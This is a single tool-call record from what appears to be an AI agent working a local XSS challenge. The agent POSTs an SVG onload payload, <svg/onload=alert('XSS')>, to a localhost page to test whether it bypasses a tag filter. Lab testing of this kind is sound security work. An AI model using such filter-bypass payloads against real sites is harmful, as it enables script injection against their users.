# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, check if SVG onload bypasses tag filter and triggers alert('XSS')","directly_call_identifier":"try_svg_onload_payload","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"auto","method":"POST","post-params":"solution=\u003csvg/onload=alert('XSS')\u003e","redirect-times":3,"show-request":"no","timeout":10,"url":"http://127.0.0.1:32794/page"},"next_movements":[{"id":"bypass_alert_unconfigurable","op":"doing"}]}
```

